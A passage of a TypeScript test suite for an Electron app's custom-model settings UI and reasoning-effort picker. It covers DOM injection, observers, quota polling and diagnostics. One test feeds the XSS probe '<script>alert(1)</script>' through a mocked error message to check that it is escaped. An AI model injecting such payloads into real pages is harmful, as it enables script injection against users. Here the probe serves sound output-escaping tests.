      maxOutputTokens: 16384,
      supportsVision: true,
      reasoningEffort: 'high',
    });

    // Prove cold save did NOT populate customModelsCache.ts with stripped pickerModels:
    // closing and re-opening menu while initial IPC is still deferred must request storage:get-custom-models again
    const callsAfterColdSave = f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length;
    menu.remove();
    const menu2 = mountMenu();
    await vi.waitFor(() => {
      expect(f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length).toBeGreaterThan(
        callsAfterColdSave,
      );
      expect(menu2.querySelector('.agy-reasoning-value')?.textContent).toBe('High');
    });

    // Resolve deferred IPC loads so customModelsCache warms with full rich model, then restore live handler
    f.handlers['storage:get-custom-models'] = () => structuredClone(f.getModels());
    while (pendingLoads.length) pendingLoads.shift()!();
    await settle();

    // Now simulate stale-target error from backend -> surfaces exact error and refreshes models
    const callsBeforeStale = f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length;
    f.handlers['storage:set-model-reasoning-effort'] = () => ({
      success: false,
      error: 'The selected model changed or is unavailable',
    });
    const row2 = menu2.querySelector<HTMLElement>('[data-model="models/cold-rich"]')!;
    await hoverPickerRow(f.dom, row2);
    const medBtn = [...f.document.querySelectorAll<HTMLButtonElement>('.agy-reasoning-option')].find(
      (btn) => btn.dataset.effort === 'medium',
    )!;
    medBtn.click();
    await vi.waitFor(() => {
      expect(f.document.querySelector('.agy-reasoning-error')?.textContent).toContain(
        'The selected model changed or is unavailable',
      );
      expect(f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length).toBeGreaterThan(
        callsBeforeStale,
      );
    });
  });

  it('mounts panel on document.body without nested role=button inside button rows, and keeps Popover top-layer when available', async () => {
    const f = await fixture(undefined, [{ ...model, reasoningEffort: 'low' }]);
    await settle();

    // Case 1: <button role="menuitem"> row without Popover API
    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML = `
      <div>Model</div>
      <button type="button" role="menuitem" data-model="models/primary"><span>Primary</span></button>
      <div role="menuitem">View Usage</div>
    `;
    f.document.body.append(menu);
    await vi.waitFor(() => expect(menu.querySelector('.agy-reasoning-trigger')).toBeTruthy());

    const btnRow = menu.querySelector<HTMLElement>('[data-model="models/primary"]')!;
    const triggerSpan = btnRow.querySelector<HTMLElement>('.agy-reasoning-trigger')!;
    expect(triggerSpan.tagName).toBe('SPAN');
    expect(triggerSpan.hasAttribute('role')).toBe(false);
    expect(triggerSpan.hasAttribute('tabindex')).toBe(false);

    triggerSpan.click();
    const bodyPanel = f.document.body.querySelector<HTMLElement>(':scope > .agy-reasoning-panel')!;
    expect(bodyPanel).toBeTruthy();
    expect(menu.querySelector('.agy-reasoning-panel')).toBeNull();
    expect(bodyPanel.hasAttribute('popover')).toBe(false);

    // Case 2: Popover API available on HTMLElement -> mounts inside menu with popover="manual"
    menu.remove();
    const showPopover = vi.fn();
    const hidePopover = vi.fn();
    Object.defineProperty(f.dom.window.HTMLElement.prototype, 'showPopover', {
      value: showPopover,
      configurable: true,
    });
    Object.defineProperty(f.dom.window.HTMLElement.prototype, 'hidePopover', {
      value: hidePopover,
      configurable: true,
    });

    const topMenu = f.document.createElement('div');
    topMenu.setAttribute('role', 'menu');
    topMenu.setAttribute('data-state', 'open');
    topMenu.innerHTML = `
      <div>Model</div>
      <div role="menuitem" data-model="models/primary"><span>Primary</span></div>
      <div role="menuitem">View Usage</div>
    `;
    f.document.body.append(topMenu);
    await vi.waitFor(() => expect(topMenu.querySelector('.agy-reasoning-trigger')).toBeTruthy());
    await hoverPickerRow(f.dom, topMenu.querySelector<HTMLElement>('[data-model="models/primary"]')!);
    const popoverPanel = topMenu.querySelector<HTMLElement>('.agy-reasoning-panel')!;
    expect(popoverPanel).toBeTruthy();
    expect(popoverPanel.getAttribute('popover')).toBe('manual');
    expect(showPopover).toHaveBeenCalledOnce();
  });

  it('does not reset the 150ms MutationObserver debounce timer on own injected mutations', async () => {
    const f = await fixture();
    await settle();
    const clearSpy = vi.spyOn(f.dom.window, 'clearTimeout');
    const setSpy = vi.spyOn(f.dom.window, 'setTimeout');

    // Open menu -> initial external mutation schedules 150ms debounce once
    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML = `
      <div>Model</div>
      <div role="menuitem" data-model="models/primary"><span>Primary</span></div>
      <div role="menuitem">View Usage</div>
    `;
    f.document.body.append(menu);
    await vi.waitFor(() => expect(menu.querySelector('.agy-reasoning-trigger')).toBeTruthy());
    await settle();

    clearSpy.mockClear();
    setSpy.mockClear();

    // Trigger own injected DOM mutations inside .agy-reasoning-control and .agy-model-search-box
    const valueEl = menu.querySelector<HTMLElement>('.agy-reasoning-value')!;
    valueEl.textContent = 'Medium';
    const searchBox = menu.querySelector<HTMLElement>('.agy-model-search-box')!;
    searchBox.append(f.document.createElement('span'));
    await settle();

    const debounceCalls = setSpy.mock.calls.filter(([, delay]) => delay === 150);
    expect(debounceCalls).toHaveLength(0);
    expect(clearSpy).not.toHaveBeenCalled();
  });

  it('uses [data-agy-reasoning-row] instead of global .flex:has(...) selectors and cleans up the attribute on close', async () => {
    const codexModel = {
      ...model,
      name: 'models/codex-perf',
      displayName: 'Codex Perf',
      externalModelName: 'codex-perf',
      reasoningEffort: 'medium',
    };
    const f = await fixture('<section id="settings"><h2>Models &amp; Usage</h2></section>', [codexModel]);
    await settle();

    const styleText = f.document.getElementById('agy-manager-style')?.textContent || '';
    expect(styleText).not.toContain(':has(');
    expect(styleText).toContain('[data-agy-reasoning-row]');

    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML = `
      <div>Model</div>
      <div role="menuitem" class="flex items-center" data-model="models/codex-perf"><span>Codex Perf</span></div>
      <div role="menuitem" aria-haspopup="menu">View Usage</div>
    `;
    f.document.body.append(menu);
    await vi.waitFor(() => expect(menu.querySelector('.agy-reasoning-value')).toBeTruthy());
    const row = menu.querySelector<HTMLElement>('[data-model="models/codex-perf"]')!;
    expect(row.getAttribute('data-agy-reasoning-row')).toBe('1');

    menu.setAttribute('data-state', 'closed');
    await vi.waitFor(() => expect(menu.querySelector('.agy-reasoning-value')).toBeNull());
    expect(row.hasAttribute('data-agy-reasoning-row')).toBe(false);
  });

  it('narrows document.body MutationObserver options (no characterData/style) and ignores Powertools, markdown, composer, and self-injected effort mutations', async () => {
    const dom = new JSDOM(
      `<!doctype html><html><body>
        <button type="button" data-testid="model-selector-trigger" data-model-label="Codex Opt">
          <span class="whitespace-nowrap">Codex Opt</span>
        </button>
        <div data-agy-powertools-root="true"><div class="pt-tip-pop"></div></div>
        <div data-markdown-root="true"></div>
        <div data-testid="planner-response-text"></div>
        <div contenteditable="true"></div>
      </body></html>`,
      { url: 'http://127.0.0.1:54321/', runScripts: 'outside-only', pretendToBeVisual: true },
    );
    openWindows.push(dom);
    await new Promise<void>((done) => dom.window.addEventListener('DOMContentLoaded', () => done(), { once: true }));
    const recorded: { isBody: boolean; options?: MutationObserverInit }[] = [];
    const realObs = dom.window.MutationObserver.prototype.observe;
    dom.window.MutationObserver.prototype.observe = function (target: Node, options?: MutationObserverInit) {
      recorded.push({ isBody: target === dom.window.document.body, options });
      return realObs.call(this, target, options);
    };
    const rafSpy = vi.fn((cb: FrameRequestCallback) => dom.window.setTimeout(() => cb(Date.now()), 0));
    dom.window.requestAnimationFrame = rafSpy as unknown as typeof dom.window.requestAnimationFrame;
    const codex = {
      ...model,
      name: 'models/codex-opt',
      displayName: 'Codex Opt',
      externalModelName: 'codex-opt',
      reasoningEffort: 'low',
    };
    Object.assign(dom.getInternalVMContext(), {
      exports: {},
      require: (id: string) => {
        if (id !== 'electron') throw new Error(`Unexpected dep ${id}`);
        return { ipcRenderer: { invoke: vi.fn().mockResolvedValue([codex]) } };
      },
    });
    runInContext(preload, dom.getInternalVMContext());
    dom.window.dispatchEvent(new dom.window.Event('DOMContentLoaded'));
    await vi.waitFor(() => {
      expect(dom.window.document.querySelector('.agy-trigger-effort')?.textContent).toBe(' Low');
    });

    const bodyObs = recorded.find((entry) => entry.isBody);
    expect(bodyObs).toBeDefined();
    expect(bodyObs!.options?.characterData).not.toBe(true);
    expect(bodyObs!.options?.attributeFilter).not.toContain('style');
    expect(bodyObs!.options?.attributeFilter).not.toContain('class');
    expect(bodyObs!.options?.attributeFilter).toEqual(
      expect.arrayContaining(['hidden', 'aria-hidden', 'data-state', 'data-model-label']),
    );

    // Wait a tick for initial setup to settle, then mutate ignored zones + self-injected effort
    await new Promise((done) => setTimeout(done, 25));
    rafSpy.mockClear();
    dom.window.document.querySelector('[data-agy-powertools-root]')!.append(dom.window.document.createElement('span'));
    dom.window.document.querySelector('[data-markdown-root]')!.append(dom.window.document.createElement('p'));
    dom.window.document
      .querySelector('[data-testid="planner-response-text"]')!
      .append(dom.window.document.createElement('span'));
    dom.window.document.querySelector('[contenteditable="true"]')!.append(dom.window.document.createElement('span'));
    // Re-appending a .agy-trigger-effort span inside trigger must be ignored (no self-trigger loop)
    const triggerSpan = dom.window.document.querySelector('[data-testid="model-selector-trigger"] > span')!;
    const existingEffort = triggerSpan.querySelector('.agy-trigger-effort')!;
    existingEffort.remove();
    triggerSpan.append(existingEffort);
    await new Promise((done) => setTimeout(done, 25));
    expect(rafSpy).not.toHaveBeenCalled();
  });

  it('skips 30s background fleet quota polling when document.hidden is true and catches up on visibilitychange', async () => {
    const dom = new JSDOM(
      '<!doctype html><html><head></head><body><section id="settings"><h2>Models &amp; Usage</h2></section></body></html>',
      { url: 'http://127.0.0.1:54321/settings', runScripts: 'outside-only', pretendToBeVisual: true },
    );
    openWindows.push(dom);
    await new Promise<void>((done) => dom.window.addEventListener('DOMContentLoaded', () => done(), { once: true }));

    let hidden = false;
    let fakeNow = 1_000_000;
    const intervals: (() => void)[] = [];
    Object.defineProperty(dom.window.document, 'hidden', { configurable: true, get: () => hidden });
    dom.window.Date.now = () => fakeNow;
    dom.window.setInterval = ((cb: () => void) => {
      intervals.push(cb);
      return intervals.length;
    }) as unknown as typeof dom.window.setInterval;

    const fleetModel = pool('models/hidden-fleet', 'acct-1');
    const invoke = vi.fn((channel: string) => {
      if (channel === 'storage:get-custom-models') return Promise.resolve([fleetModel]);
      if (channel === 'storage:get-provider-presets') return Promise.resolve(presets);
      if (channel === 'storage:google-pool-status') return Promise.resolve({ success: true, accounts: [] });
      if (channel === 'storage:google-test-account') return Promise.resolve({ success: true, quota: { buckets: [] } });
      return Promise.resolve({ success: true });
    });
    Object.assign(dom.getInternalVMContext(), {
      exports: {},
      require: (id: string) => {
        if (id !== 'electron') throw new Error(`Unexpected dep ${id}`);
        return { ipcRenderer: { invoke } };
      },
    });
    runInContext(preload, dom.getInternalVMContext());
    dom.window.dispatchEvent(new dom.window.Event('DOMContentLoaded'));

    await vi.waitFor(() =>
      expect(invoke).toHaveBeenCalledWith('storage:google-test-account', {
        modelName: 'models/hidden-fleet',
        accountId: 'acct-1',
      }),
    );
    expect(intervals.length).toBeGreaterThanOrEqual(1);
    invoke.mockClear();

    // While hidden, firing the 30s interval even past the 120s TTL must NOT poll quotas
    hidden = true;
    fakeNow += 125_000;
    for (const tick of intervals) tick();
    await settle();
    expect(invoke.mock.calls.filter(([ch]) => ch === 'storage:google-test-account')).toHaveLength(0);

    // Restoring visibility triggers a single catch-up quota refresh
    hidden = false;
    dom.window.document.dispatchEvent(new dom.window.Event('visibilitychange'));
    await vi.waitFor(() =>
      expect(invoke.mock.calls.filter(([ch]) => ch === 'storage:google-test-account')).toHaveLength(1),
    );
  });

  it('capitalizes headings, sorts active groups first, renders role/effort pills, and persists config, disabled, and group-collapse toggles', async () => {
    const disabledOpenAi = {
      ...model,
      name: 'models/gpt-4o',
      displayName: 'GPT-4o',
      provider: 'openai',
      apiUrl: 'https://api.openai.com/v1/chat/completions',
      externalModelName: 'gpt-4o',
      enabled: false,
    };
    const disabledOllama = {
      ...model,
      name: 'models/llama3',
      displayName: 'Llama 3',
      provider: 'ollama',
      apiUrl: 'http://localhost:11434/v1/chat/completions',
      externalModelName: 'llama3',
      enabled: false,
    };
    const activeCustom = {
      ...model,
      name: 'models/cockpit-gpt-6.2-astra',
      displayName: 'Codex 6.2 Astra',
      provider: 'custom',
      apiFormat: 'openai',
      apiUrl: 'http://localhost:57756/v1',
      externalModelName: 'gpt-6.2-astra',
      reasoningEffort: 'high',
      nativeRoles: ['orchestrator', 'executor'],
      enabled: true,
    };
    const unknownProvider = {
      ...model,
      name: 'models/custom-gateway',
      displayName: 'Gateway Alpha',
      provider: 'my-gateway',
      apiUrl: 'https://gw.example/v1',
      externalModelName: 'alpha-1',
      enabled: false,
    };

    const f = await fixture('<section id="settings"><h2>Models &amp; Usage</h2></section>', [
      disabledOpenAi,
      disabledOllama,
      activeCustom,
      unknownProvider,
    ]);

    // 1. Capitalized update title and provider group headings
    const updateCard = f.document.querySelector('#agy-custom-models-section .agy-update-card')!;
    expect(updateCard.querySelector('.agy-row-name')?.textContent).toBe('CustGrav');
    expect(updateCard.textContent).toContain('Thanhh2615/CustGrav');

    const groupNames = Array.from(f.document.querySelectorAll('#agy-custom-models-content .agy-group-name')).map(
      (el) => el.textContent,
    );
    expect(groupNames).toEqual(['Custom Endpoint', 'OpenAI', 'Ollama', 'My Gateway']);

    // Active custom row preserves exact .agy-row-title contract and shows crisp effort + role pills
    const activeRow = f.document.querySelector<HTMLElement>('[data-model-name="models/cockpit-gpt-6.2-astra"]')!;
    expect(activeRow.querySelector('.agy-row-title .agy-row-dot')).toBeNull();
    expect(activeRow.querySelector('.agy-row-title strong')).toBeNull();
    expect(activeRow.querySelector('.agy-row-meta')?.textContent).toContain('Enabled');
    expect(activeRow.querySelector('.agy-row-meta')?.textContent).toContain('Effort: High');
    expect(activeRow.querySelector('.agy-row-meta')?.textContent).toContain('Orchestrator');
    expect(activeRow.querySelector('.agy-row-meta')?.textContent).toContain('Executor');

    // 2. Native role="switch" toggles for Configuration tools and Show disabled models
    const configSwitch = f.document.getElementById('agy-toggle-config') as HTMLButtonElement;
    const disabledSwitch = f.document.getElementById('agy-toggle-disabled') as HTMLButtonElement;
    expect(configSwitch?.getAttribute('role')).toBe('switch');
    expect(configSwitch?.getAttribute('aria-checked')).toBe('true');
    expect(disabledSwitch?.getAttribute('role')).toBe('switch');
    expect(disabledSwitch?.getAttribute('aria-checked')).toBe('true');

    const configPanel = f.document.getElementById('agy-config-tools-panel') as HTMLElement;
    expect(configPanel.hidden).toBe(false);
    configSwitch.click();
    await settle();
    expect(configSwitch.getAttribute('aria-checked')).toBe('false');
    expect(configPanel.hidden).toBe(true);
    expect(f.document.getElementById('agy-custom-models-section')?.dataset.configOpen).toBe('false');
    expect(activeRow.querySelector<HTMLElement>('.agy-row-secondary')?.hidden).toBe(true);
    expect(f.document.querySelector<HTMLElement>('.agy-group-actions')?.hidden).toBe(true);

    // Toggle Show disabled models OFF -> only the active Custom Endpoint group remains visible
    disabledSwitch.click();
    await settle();
    expect(disabledSwitch.getAttribute('aria-checked')).toBe('false');
    const visibleGroupNames = Array.from(f.document.querySelectorAll('#agy-custom-models-content .agy-group-name')).map(
      (el) => el.textContent,
    );
    expect(visibleGroupNames).toEqual(['Custom Endpoint']);
    expect(f.document.getElementById('agy-toggle-disabled-desc')?.textContent).toContain('3 hidden');

    // Persisted preferences survive a settings pane replacement/remount
    const rawPrefs = f.dom.window.localStorage.getItem('agy_custom_models_ui_prefs_v1');
    expect(rawPrefs).toBeTruthy();
    const section = f.document.getElementById('settings')!;
    section.innerHTML = '<h2>Models &amp; Usage</h2>';
    await vi.waitFor(() => {
      const remountedConfig = f.document.getElementById('agy-toggle-config');
      const remountedDisabled = f.document.getElementById('agy-toggle-disabled');
      expect(remountedConfig?.getAttribute('aria-checked')).toBe('false');
      expect(remountedDisabled?.getAttribute('aria-checked')).toBe('false');
    });
    expect(f.document.querySelectorAll('#agy-custom-models-content .agy-group-name')).toHaveLength(1);

    // 3. Group collapse toggle collapses card and persists
    const groupToggle = f.document.querySelector<HTMLButtonElement>('#agy-custom-models-content .agy-group-toggle')!;
    const groupCard = f.document.querySelector<HTMLElement>('#agy-custom-models-content .agy-group-card')!;
    expect(groupToggle.getAttribute('aria-expanded')).toBe('true');
    expect(groupCard.id).toBeTruthy();
    expect(groupToggle.getAttribute('aria-controls')).toBe(groupCard.id);
    expect(groupCard.hidden).toBe(false);
    groupToggle.click();
    await settle();
    expect(groupToggle.getAttribute('aria-expanded')).toBe('false');
    expect(groupCard.hidden).toBe(true);
    groupToggle.click();
    await settle();
    expect(groupToggle.getAttribute('aria-expanded')).toBe('true');
    expect(groupCard.hidden).toBe(false);

    // Re-enable disabled models switch and verify all groups return
    f.document.getElementById('agy-toggle-disabled')!.click();
    await settle();
    expect(f.document.querySelectorAll('#agy-custom-models-content .agy-group-name')).toHaveLength(4);
  });

  it('shows disabled empty state when all models are disabled and show-disabled is toggled off, and restores via Show all models', async () => {
    const disabledOpenAi = {
      ...model,
      name: 'models/gpt-4o',
      displayName: 'GPT-4o',
      provider: 'openai',
      apiUrl: 'https://api.openai.com/v1/chat/completions',
      externalModelName: 'gpt-4o',
      enabled: false,
    };
    const disabledAnthropic = {
      ...model,
      name: 'models/claude-3-5-sonnet-latest',
      displayName: 'Claude 3.5 Sonnet',
      provider: 'anthropic',
      apiUrl: 'https://api.anthropic.com/v1/messages',
      externalModelName: 'claude-3-5-sonnet-latest',
      enabled: false,
    };

    const f = await fixture('<section id="settings"><h2>Models &amp; Usage</h2></section>', [
      disabledOpenAi,
      disabledAnthropic,
    ]);

    const disabledSwitch = f.document.getElementById('agy-toggle-disabled') as HTMLButtonElement;
    disabledSwitch.click();
    await settle();

    const emptyState = f.document.getElementById('agy-disabled-empty-state');
    expect(emptyState).not.toBeNull();
    expect(emptyState?.textContent).toContain('2 disabled models hidden.');
    expect(f.document.querySelectorAll('#agy-custom-models-content .agy-group-name')).toHaveLength(0);

    const showAllBtn = Array.from(emptyState?.querySelectorAll('button') || []).find(
      (btn) => btn.textContent === 'Show all models',
    );
    expect(showAllBtn).toBeTruthy();
    showAllBtn!.click();
    await settle();

    expect(disabledSwitch.getAttribute('aria-checked')).toBe('true');
    expect(f.document.getElementById('agy-disabled-empty-state')).toBeNull();
    expect(f.document.querySelectorAll('#agy-custom-models-content .agy-group-name')).toHaveLength(2);
  });

  it('supports openai-responses API format, provider label, and reasoning effort in the Add/Edit modal and list', async () => {
    const f = await fixture();
    await f.click('Add model');

    const formatSelect = f.document.getElementById('agy-api-format') as HTMLSelectElement;
    const optionValues = [...formatSelect.options].map((o) => o.value);
    expect(optionValues).toContain('openai-responses');

    f.input('agy-api-format', 'openai-responses');
    formatSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    f.input('agy-api-url', 'https://api.openai.com/v1/responses');
    f.input('agy-api-key', 'sk-responses-test-key');
    f.input('agy-model-id', 'gpt-5');
    f.input('agy-display-name', 'GPT-5 Responses');
    f.input('agy-model-name', 'models/gpt-5-responses');
    f.input('agy-reasoning-effort', 'high');
    await f.click('Save model');

    const saved = f.getModels().find((entry) => entry.name === 'models/gpt-5-responses');
    expect(saved).toMatchObject({
      apiFormat: 'openai-responses',
      reasoningEffort: 'high',
      externalModelName: 'gpt-5',
    });

    // Verify provider display label and reasoning effort support for openai-responses provider
    const f2 = await fixture('<section id="settings"><h2>Models &amp; Usage</h2></section>', [
      {
        ...model,
        name: 'models/o3-responses',
        displayName: 'o3 Responses',
        provider: 'openai-responses',
        apiFormat: 'openai-responses',
        apiUrl: 'https://api.openai.com/v1/responses',
        externalModelName: 'o3',
        reasoningEffort: 'medium',
        supportedReasoningEfforts: ['low', 'medium', 'high'],
      },
    ]);
    expect(f2.document.querySelector('.agy-group-name')?.textContent).toBe('OpenAI Responses');
    const respBtn = Array.from(f2.document.querySelectorAll<HTMLButtonElement>('button')).find(
      (btn) => btn.textContent === 'Effort variants',
    )!;
    expect(respBtn.dataset.agyTooltip).toContain('thinking levels declared for this model');
  });

  it('runs tool-calling probe inline from model row with tooltip disclosure and escapes error text safely', async () => {
    const f = await fixture();
    const row = f.document.querySelector<HTMLElement>('#agy-custom-models-content [data-model-name="models/primary"]')!;
    const toolBtn = Array.from(row.querySelectorAll<HTMLButtonElement>('button')).find(
      (btn) => btn.textContent === 'Test tools',
    )!;
    expect(toolBtn.dataset.agyTooltip).toContain('ping_check');
    expect(toolBtn.dataset.agyTooltip).toContain('may charge');
    expect(f.invoke).not.toHaveBeenCalledWith('storage:test-model-tools', expect.anything());

    await f.click('Test tools', row);
    expect(f.document.getElementById('agy-modal-card')).toBeNull();
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:test-model-tools',
      expect.objectContaining({ name: model.name, apiKey: '********' }),
    );
    expect(row.querySelector('.agy-status')?.textContent).toContain(
      'Tool calling verified (ping_check + round-trip OK, 34 ms).',
    );

    // Verify failure path escapes error text safely inline without creating DOM script nodes
    f.handlers['storage:test-model-tools'] = () => ({
      success: false,
      status: 200,
      toolCalled: false,
      latencyMs: 18,
      error: 'Model replied with text instead of <script>alert(1)</script> tool call.',
    });
    await f.click('Test tools', row);
    expect(row.querySelector('.agy-status')?.textContent).toContain(
      'Model replied with text instead of <script>alert(1)</script> tool call.',
    );
    expect(row.querySelector('script')).toBeNull();
  });

  it('runs tool-calling probe with draft connection payload inside the Add/Edit model modal', async () => {
    const f = await fixture();
    await f.click('Add model');
    f.input('agy-api-format', 'openai-responses');
    f.input('agy-api-url', 'https://api.openai.com/v1/responses');
    f.input('agy-api-key', 'sk-draft-tool-key');
    f.input('agy-model-id', 'gpt-5-mini');

    await f.click('Test tools (may incur charges)');
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:test-model-tools',
      expect.objectContaining({
        apiFormat: 'openai-responses',
        apiUrl: 'https://api.openai.com/v1/responses',
        apiKey: 'sk-draft-tool-key',
        externalModelName: 'gpt-5-mini',
      }),
    );
    expect(f.document.getElementById('agy-modal-card')!.textContent).toContain(
      'Tool calling verified (ping_check + round-trip OK, 34 ms).',
    );
  });

  it('renders tool test kind, TTFT, Fallback, route reason, Cache ?, and cacheCreateTokens in Diagnostics', async () => {
    const f = await fixture();
    f.handlers['storage:get-diagnostics'] = () => ({
      success: true,
      active: 0,
      capacity: 200,
      summary: {
        requests: 2,
        succeeded: 2,
        failed: 0,
        cancelled: 0,
        measuredRequests: 2,
        measuredInputRequests: 2,
        measuredOutputRequests: 2,
        measuredCachedRequests: 1,
        measuredCacheCreateRequests: 1,
        cacheUnknownRequests: 1,
        inputTokens: 150,
        outputTokens: 60,
        cachedTokens: 40,
        cacheCreateTokens: 25,
      },
      recentModels: ['models/primary'],
      requests: [
        {
          id: 'diag-1',
          timestamp: Date.now(),
          model: 'models/primary',
          provider: 'openai-responses',
          outcome: 'succeeded',
          status: 200,
          latencyMs: 120,
          ttftMs: 42,
          stream: true,
          kind: 'tool-test',
          inputTokens: 100,
          outputTokens: 30,
          cacheUnknown: true,
          fallbackUsed: true,
          routeReason: 'primary-429',
        },
        {
          id: 'diag-2',
          timestamp: Date.now(),
          model: 'models/claude',
          provider: 'anthropic',
          outcome: 'succeeded',
          status: 200,
          latencyMs: 95,
          stream: false,
          kind: 'request',
          inputTokens: 50,
          outputTokens: 30,
          cachedTokens: 40,
          cacheCreateTokens: 25,
        },
      ],
    });

    await f.click('Diagnostics');
    const summaryText = f.document.getElementById('agy-diagnostics-summary')!.textContent || '';
    expect(summaryText).toContain('150 input');
    expect(summaryText).toContain('60 output');
    expect(summaryText).toContain('40 cached');
    expect(summaryText).toContain('25 cache create');
    expect(summaryText).toContain('1 unknown cache');

    const requestsText = f.document.getElementById('agy-diagnostics-requests')!.textContent || '';
    expect(requestsText).toContain('tool test');
    expect(requestsText).toContain('TTFT 42 ms');
    expect(requestsText).toContain('Fallback');
    expect(requestsText).toContain('primary-429');
    expect(requestsText).toContain('Cache ?');
    expect(requestsText).toContain('25 cache create');
  });

  it('displays Avg TTFT, Cache hit rate, deduplicates routeReason, and resets circuit breakers in Diagnostics', async () => {
    const f = await fixture();
    f.handlers['storage:get-diagnostics'] = () => ({
      success: true,
      active: 1,
      capacity: 200,
      summary: {
        requests: 3,
        succeeded: 3,
        failed: 0,
        cancelled: 0,
        measuredRequests: 3,
        measuredInputRequests: 3,
        measuredOutputRequests: 3,
        measuredCachedRequests: 2,
        measuredCacheCreateRequests: 0,
        cacheUnknownRequests: 0,
        inputTokens: 300,
        outputTokens: 90,
        cachedTokens: 150,
        cacheCreateTokens: 0,
        avgLatencyMs: 210,
        avgTtftMs: 58,
        cacheHitRatePct: 50,
      },
      recentModels: ['models/primary'],
      requests: [
        {
          id: 'diag-tt',
          timestamp: Date.now(),
          model: 'models/primary',
          provider: 'openai',
          outcome: 'succeeded',
          status: 200,
          latencyMs: 110,
          stream: false,
          kind: 'tool-test',
          routeReason: 'tool-test',
        },
        {
          id: 'diag-fb',
          timestamp: Date.now(),
          model: 'models/backup',
          provider: 'anthropic',
          outcome: 'succeeded',
          status: 200,
          latencyMs: 180,
          stream: true,
          kind: 'request',
          fallbackUsed: true,
          routeReason: 'fallback',
        },
      ],
    });

    await f.click('Diagnostics');
    const summaryText = f.document.getElementById('agy-diagnostics-summary')!.textContent || '';
    expect(summaryText).toContain('Avg TTFT 58 ms');
    expect(summaryText).toContain('Cache hit 50%');

    const requestsText = f.document.getElementById('agy-diagnostics-requests')!.textContent || '';
    expect(requestsText).toContain('tool test');
    expect(requestsText).not.toContain('tool-test');
    expect(requestsText).toContain('Fallback');
    expect(requestsText).not.toContain('Fallback (fallback)');

    await f.click('Reset circuit breakers', f.document.getElementById('agy-modal-card')!);
    expect(f.invoke).toHaveBeenCalledWith('storage:reset-circuits');
    expect(f.document.getElementById('agy-modal-card')!.textContent).toContain('Circuit breakers reset (2 cleared).');
  });

  it('positions Thinking effort submenu flush against the main menu and renders a native glass tooltip on info click/hover', async () => {
    const codexModel = {
      ...model,
      name: 'models/codex-sol',
      displayName: 'Codex 6.2 Sol',
      externalModelName: 'gpt-6.2-sol',
      reasoningEffort: 'xhigh',
      defaultReasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'medium', 'high', 'xhigh', 'max', 'ultra'],
    };
    const f = await fixture('<section id="settings"><h2>Models &amp; Usage</h2></section>', [codexModel]);
    await settle();

    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML = `
      <div>Model</div>
      <div role="menuitem" class="flex items-center" data-model="models/codex-sol">
        <span>Codex 6.2 Sol</span>
      </div>
      <div role="menuitem" aria-haspopup="menu">View Usage</div>
    `;
    f.document.body.append(menu);
    await vi.waitFor(() => expect(menu.querySelector('.agy-reasoning-value')).toBeTruthy());

    const row = menu.querySelector<HTMLElement>('[data-model="models/codex-sol"]')!;
    vi.spyOn(menu, 'getBoundingClientRect').mockReturnValue({
      x: 40,
      y: 10,
      left: 40,
      top: 10,
      right: 355,
      bottom: 290,
      width: 315,
      height: 280,
      toJSON: () => ({}),
    } as DOMRect);
    vi.spyOn(row, 'getBoundingClientRect').mockReturnValue({
      x: 44,
      y: 120,
      left: 44,
      top: 120,
      right: 351,
      bottom: 146,
      width: 307,
      height: 26,
      toJSON: () => ({}),
    } as DOMRect);

    const panel = (await hoverPickerRow(f.dom, row))!;
    expect(panel).toBeTruthy();
    // Flush against menuRect.right (355px) with zero redundant gap
    expect(panel.style.left).toBe('355px');

    // Info icon must be an interactive button without raw browser title attribute
    const infoBtn = panel.querySelector<HTMLElement>('.agy-reasoning-info')!;
    expect(infoBtn.tagName).toBe('BUTTON');
    expect(infoBtn.getAttribute('title')).toBeNull();

    // Clicking (i) opens the native glass tooltip and links aria-describedby
    infoBtn.click();
    const tooltip = panel.querySelector<HTMLElement>('.agy-reasoning-tooltip')!;
    expect(tooltip).toBeTruthy();
    expect(tooltip.getAttribute('role')).toBe('tooltip');
    expect(tooltip.classList.contains('agy-overlay')).toBe(true);
    expect(tooltip.classList.contains('surface-glass')).toBe(true);
    expect(tooltip.hidden).toBe(false);
    expect(infoBtn.getAttribute('aria-describedby')).toBe(tooltip.id);
    expect(infoBtn.getAttribute('aria-expanded')).toBe('true');

    // Clicking (i) again toggles the tooltip closed
    infoBtn.click();
    expect(tooltip.hidden).toBe(true);
    expect(infoBtn.getAttribute('aria-expanded')).toBe('false');

    // Hovering (i) opens the tooltip and leaving closes it cleanly
    infoBtn.dispatchEvent(new f.dom.window.MouseEvent('mouseenter', { bubbles: true }));
    expect(tooltip.hidden).toBe(false);
    infoBtn.dispatchEvent(new f.dom.window.MouseEvent('mouseleave', { bubbles: true }));
    expect(tooltip.hidden).toBe(true);
  });

  it('renders the custom API Spark Node logo on custom picker rows and composer trigger, and cleans up on native switch or close', async () => {
    const codexModel = {
      ...model,
      name: 'models/codex-astra',
      displayName: 'Codex 6.2 Astra',
      externalModelName: 'gpt-6.2-astra',
      reasoningEffort: 'low',
    };
    const f = await fixture(
      '<button data-testid="model-selector-trigger" data-model-label="Codex 6.2 Astra"><span class="whitespace-nowrap">Codex 6.2 Astra</span></button>',
      [codexModel],
    );
    await settle();

    // Composer trigger gets custom API Spark Node logo when custom model is active
    const trigger = f.document.querySelector<HTMLElement>('[data-testid="model-selector-trigger"]')!;
    await vi.waitFor(() => {
      const triggerIcon = trigger.querySelector('.agy-custom-model-icon.agy-trigger-icon svg');
      expect(triggerIcon).toBeTruthy();
      expect(triggerIcon?.querySelectorAll('circle').length).toBe(5);
    });

    // Switching trigger to a native model removes the custom trigger icon
